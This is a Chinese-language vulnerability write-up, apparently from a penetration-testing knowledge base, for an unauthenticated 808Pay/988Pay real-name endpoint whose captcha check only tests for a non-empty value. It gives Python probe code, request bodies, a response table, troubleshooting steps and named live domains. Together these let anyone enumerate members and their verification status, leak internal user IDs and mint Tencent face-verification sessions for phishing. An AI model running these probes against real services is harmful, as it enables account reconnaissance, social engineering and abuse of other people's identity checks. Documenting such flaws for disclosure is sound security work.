# 808Pay/988Pay 会员实名接口 face_verified_h5：图形码仅验非空 + 实名三态枚举 + 为任意已实名用户现铸腾讯 KYC 会话

## 0. 一句话

匿名 POST `/api/v1/mms/home/face_verified_h5`，body 只需
`{"captchaId":"<任意非空>","username":"<候选>","deviceId":"<32位hex>"}`，
服务端**只检查 captchaId 是不是空串**（不校验图形码本身），于是：

- `code:0` + `data` = 一张 `https://kyc1.qcloud.com/api/web/login?...` 腾讯云人脸核身会话 URL
  （会员**存在且已实名**，并顺带泄露内部 accountNo/userId / orderNo / faceId / 40 位 sign）
- `14001` = 会员**存在但未实名**
- `14020` = 会员**不存在**

三态构成稳定的「会员存在性 + 实名状态」oracle，同时该接口是一个**KYC 会话铸造机**。

## 1. 前置条件

- 无（匿名，不需要账号 / Token / Cookie / 任何验证码）
- 请求体为 JSON，含 `captchaId` / `username` / `deviceId` 三个字段，`captchaId` 任意非空字符串即可，
  `deviceId` 任意 32 位 hex
- 前端经 APISIX `/svc` 的 ECDH + AES-256-GCM 加密通道提交；也可经任一存活线路域（如
  `https://signalset.zhuhfu.com`）的同款 `/svc` 通道发同一请求（同后端集群）
- 执行机有系统代理时必须 `requests(trust_env=False)` / `curl --noproxy '*'`，否则回包被代理页改写

## 2. 调用（复用 /svc 加密客户端）

加密信封（`/key/v3/get` 取 P-256 服务器 JWK → ECDH → HKDF → AES-256-GCM，
头 `X-Key` / `X-Sign` / `X-Encrypt-Ver: 3` / `X-Encrypt-Timestamp` / `X-Encrypt-Signature`）与
**kb#39511（808pay-line-domain-unauth-device-approve-account-state-oracl）正文里的 `EncClient` 完全一致**，
直接复用，只改 path 与 body：

```python
from <复用 kb#39511 的 EncClient 定义> import EncClient

c = EncClient(); c.load_server_key()      # GET /key/v3/get → 建会话密钥

PATH = "/api/v1/mms/home/face_verified_h5"
DEV  = "a1b2c3d4e5f60718293a4b5c6d7e8f91"  # 任意 32 位 hex

def probe(username, captcha="abc"):
    body = {"captchaId": captcha, "username": username, "deviceId": DEV}
    r = c.post(PATH, body)                # 与 kb#39511 相同：POST 签名对象是明文 body
    print(username, r["status"], r.get("decrypted") or r["raw"])
    return r

# 阴性基线（必做）
probe("zz_nonexist_9x7q")
# 三态判定
for u in ["<候选1>", "<候选2>"]:
    probe(u)
# 证明只验非空：同账号 captcha="" → 400 验证码不能为空
probe("<已实名候选>", captcha="")
```

若该线路节点 8080 明文可直连，可省掉信封直接发同构 JSON POST；打不通再走 `/svc`。

## 3. 判据表

| 观察 | 含义 |
|---|---|
| HTTP 200 `{"code":0,"msg":"获取成功","data":"https://kyc1.qcloud.com/api/web/login?appId=...&nonce=...&orderNo=...&faceId=tx11...&url=https://cbk.<域>/lf/cb/<n>/<n>/tencertface&userId=<内部uid>&sign=<40位大写HEX>&version=1.0.0&from=browser"}` | 会员**存在且已实名**；已为其铸出有效 KYC 会话，并泄露内部 accountNo/userId、orderNo、faceId、sign |
| HTTP 500 `{"code":14001,"msg":"姓名信息不存在"}` | 会员**存在**、未完成实名 |
| HTTP 500 `{"code":14020,"msg":"会员不存在"}` | 会员**不存在**（阴性基线，先跑随机名确认 oracle 正常） |
| HTTP 400 `{"code":-1,"msg":"验证码不能为空"}` | `captchaId` 空/缺失 → 证明服务端仅做非空校验，不校验图形码本身 |

`data` 中的会话 URL 可直接在浏览器打开，进入腾讯云人脸核身的活体采集页（绑定该 username 的身份）。
每次对同一已实名 username 请求都会**新铸一张会话**，`nonce`/`orderNo`/`faceId`/`sign` 随单变化。

## 4. 边界与负结论（别越界下结论）

- **不是账号提级 / 资金接管**：会话最终要求**本人活体人脸**，核身结果绑定该身份；
  未取得他人账号会话、未取得 token、不能改绑或转账。
- **回跳不可劫持**：注入 `url` / `returnUrl` / `faceCheckApiType=https://evil.example/...` 均被忽略，
  返回的 `url` 仍为平台自有回调域，不能把会话重定向到验证者域。
- **sign 不可离线复算**：`appId` 在 `IDAg5uJ0` / `IDAG8kMM` / `IDAa4K9i` 间轮换，
  `nonce`/`orderNo` 为 UUIDv7（含时间），`sign` 每单 40 位大写 HEX 且随单变化；
  appSecret 不在任何已泄露配置中（同系 flagd 条目亦无），无法自造会话。
- **实际影响**：实名状态 / 内部 accountNo、userId 侦察（可用于社工、筛重点账号）+ 为任意已实名用户反复铸会话
  → 消耗平台腾讯云核身配额、可作诱导活体采集的钓鱼素材。故定 medium，不是 critical。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| 400 `-1` 验证码不能为空 | `captchaId` 为空/缺失（本缺陷恰恰如此） |
| 解密失败 / 乱码 | 换了线路节点仍复用旧会话密钥 → 重新 `GET /key/v3/get` |
| 401 `10004` | 打到了需要认证的接口，不是本端点 |
| 全部 14020 且响应像默认页 | 打错线路节点 / label 常量取错导致签名被拒 / 被 WAF 兜底 |
| 响应被截断成 HTML | 本机代理介入，`trust_env=False` / `--noproxy '*'` |
| 首个请求 5xx、后续正常 | 线路节点抖动，换下一个存活节点（同后端集群） |

## 6. 同系关联面（组合用）

- kb#39511 `device_approve` 账号存在性 + 设备审核状态 oracle（对任意用户名可用，含大小写不敏感）
- kb#39503 `check_username`（本实例恒真、防枚举）与 carouselConfig 过度返回
- flagd ResolveAll 匿名读全量特性开关（含线路/DNS token、测试账号名单）
- 明文 80/8080 承载登录 SPA 与 /key/v3/get 公钥（on-path 可解口令）

## 7. 第二实例复核：p / po.yichuanguandao.com（task#35 / finding 808）

同一代码族 `p.` / `po.` 前缀域与 `ps.` 同构同后端，本端点逐项一致，可互换使用：

- 入口：`POST https://po.yichuanguandao.com/api/v1/mms/home/face_verified_h5`（`p.yichuanguandao.com` 同构，
  两域对同批 username 返回逐项一致：同 userId、同 `cbk.<域>` 回调域族）
- 信封：`GET /key/v3/get` 免认证取 P-256 JWK → ECDH-HKDF/AES-256-GCM（`/svc` v3），与 ps. 实例相同
- 实测三态（全程无 Authorization / 无 Cookie）：
  - `{"captchaId":"abc","username":"<随机不存在名>","deviceId":"<32hex>"}` → **HTTP 500 `{"code":14020,"msg":"会员不存在"}`**（阴性基线）
  - `{"captchaId":"","username":"<任意>",...}` → **HTTP 400 `{"code":-1,"msg":"验证码不能为空"}`**（缺字段同）→ 只验非空
  - `{"captchaId":"abc","username":"<已实名样本>",...}` → **HTTP 200 `{"code":0,"msg":"获取成功","data":"https://kyc1.qcloud.com/api/web/login?appId=IDAa4K9i&nonce=<脱敏>&orderNo=<脱敏>&faceId=tx11<脱敏>&url=https://cbk.kfyvnm.com/lf/cb/3/15/tencertface&userId=u17019<脱敏>&sign=<40位大写HEX,已脱敏>&version=1.0.0&from=browser"}`**
  - 多个已实名样本先后返回 `code:0`，`userId` / `sign` 各不相同 → 每次现铸一张会话
  - 存在未实名样本 → **HTTP 500 `{"code":14001,"msg":"姓名信息不存在"}`**
- 结论：与 task#36 的 ps.dckjwang.cn 实例无差异，同一缺陷、同一影响面（枚举 + KYC 会话铸造 + 内部标识泄露）。